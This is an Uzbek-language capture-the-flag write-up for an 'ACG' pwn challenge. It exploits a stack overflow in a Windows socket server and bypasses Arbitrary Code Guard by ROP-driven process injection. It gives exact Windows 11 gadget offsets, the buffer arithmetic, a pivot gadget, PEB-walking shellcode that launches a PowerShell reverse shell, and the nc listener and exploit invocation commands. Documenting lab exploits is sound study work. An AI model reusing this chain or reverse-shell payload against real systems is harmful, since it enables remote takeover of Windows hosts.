# 01 — ACG

| | |
|---|---|
| Fayl | `ACG.zip` (WinZip AES, parol `V01D`) → `vuln_sock_player.exe` (Windows x64, 4444-port socket server) |
| Kategoriya | Pwn / ACG bypass |
| Holat | 🟡 Local versiya isbotlangan; remote flag serverda |
| Local flag | `FLAG{wine_test_123}` (`work/acg/flag.txt`) |

## 1. Zaiflik

1. Server `VirtualAlloc(..., PAGE_EXECUTE_READWRITE)` muvaffaqiyatini chop etadi (Wine da OK, real ACG da bloklanadi).
2. `NTDLL, KERNELBASE, KERNEL32, WS2_32, EXE, STACK` leak qiladi.
3. `recv` gacha 10000 bayt oladi, `OK` yuboradi, keyin `handle_payload` ni 5 ta rekursiv `FUN_1400010f0` freymi orqali chaqiradi.
4. `handle_payload`: `memcpy(local_1f8, buf, len)` — 488 baytli stack buferga. Klassik stack buffer overflow.

## 2. Nega klassik ROP ishlamaydi

Barcha executable qilish yo‘llari (`VirtualProtect`, `VirtualAlloc`) `NtProtectVirtualMemory` / `NtAllocateVirtualMemory` orqali ACG darvozasidan o‘tadi; thread ACG dan chiqmagan bo‘lsa `STATUS_DYNAMIC_CODE_BLOCKED`.

## 3. Bypass: process injection (K45W4Ra)

1. **Stage 1 (qurbon):** ROP: `OpenProcess(PROCESS_ALL_ACCESS, PID)` → `WriteProcessMemory(hProc, KERNELBASE+0x3B6EB8, blob, len)` (har prosesda bir xil VMA dagi `.data`) → `CreateRemoteThread(hProc, PIVOT, SEC)`, `lpParameter = SEC`.
2. **Pivot** `ntdll+0x16BA55`: `mov rdx,[rcx+0x50]; mov rbp,[rcx+0x18]; mov rsp,[rcx+0x10]; jmp rdx` — `lpParameter` `rcx` da, shuning uchun `SEC+0x10` yangi RSP, `SEC+0x50` sakrash manzili.
3. **Remote ROP:** stub sahifani `VirtualProtect(..., PAGE_EXECUTE_READ, ...)` (faqat RX — target da qonuniy), keyin `mov rsp, gs:[8]; sub rsp, 0x800` (haqiqiy stack, `WinExec`/`CreateProcessInternalW` ~0x2700 bayt stack yemaydi), keyin shellcode ga.
4. **Shellcode:** PEB (`gs:[0x60]`) → `Ldr` → `InLoadOrderModuleList` → `kernel32.dll` topish → export jadvali → `GetProcAddress` → `WinExec(powershell reverse shell)`.

## 4. Buffer arifmetikasi

`handle_payload` buferi `STACK - 0x63c0` da (chop etilgan `buffer @` bilan tekshirilgan). Birinchi boshqariladigan qword offset 496 da (return address), chain 504 dan boshlanadi. Blob chain dan keyin, `mov rdx, rsp; call rax` delta-sled (`add rdx,0x20; add rax,rdx; ret` × 21) bilan topiladi.

## 5. Gadgetlar (Windows 11 offsetlar)

`pop rcx` ntdll+0x126E3E · `pop rdx` +0x2FFD2 · `pop r8` +0x6AB35 · `pop r9,r10,r11` +0x1274D6 · `ret` +0x1159 · `add rsp,0x38; ret` +0x18C6D · pivot +0x16BA55 · `OpenProcess` kernelbase+0x1BEE0 · `WriteProcessMemory` +0x8E1B0 · `CreateRemoteThread` +0x18E240 · `VirtualProtect` +0xC2260 · `mov rcx,r14; call r13` ucrtbase+0x4A4A1.

## 6. Ishga tushirish

```bash
nc -l -p 4445 &   # reverse shell tinglovchisi
python3 writeups/ACG/exploit.py <HOST> <PORT> <PID> [LHOST] [LPORT]
```

Yordamchi variantlar: `solve.py` (Wine da `VirtualProtect` → shellcode, `calc.exe` + `PWNED`), `exp_agc.py` (pure ROP, `flag.txt` ni `CreateFileA`/`ReadFile` bilan o‘qib `send` orqali chiqaradi — ntdll/kernelbase offsetlarini target DLL laridan avtomatik topadi), `writeups/ACG/remote_test.py` (remote chain + shellcode ni Wine da tekshiradi).

## 7. Tuzoqlar

- Wine da ACG yo‘q — `VirtualProtect` in-process ishlar ekan, bu haqiqiy ACG ni isbotlamaydi.
- DLL offsetlari build ga bog‘liq: `exp_agc.py` ularni target image dan o‘qiydi, qattiq yozilgan offsetlar faqat `writeups/ACG/exploit.py` da.
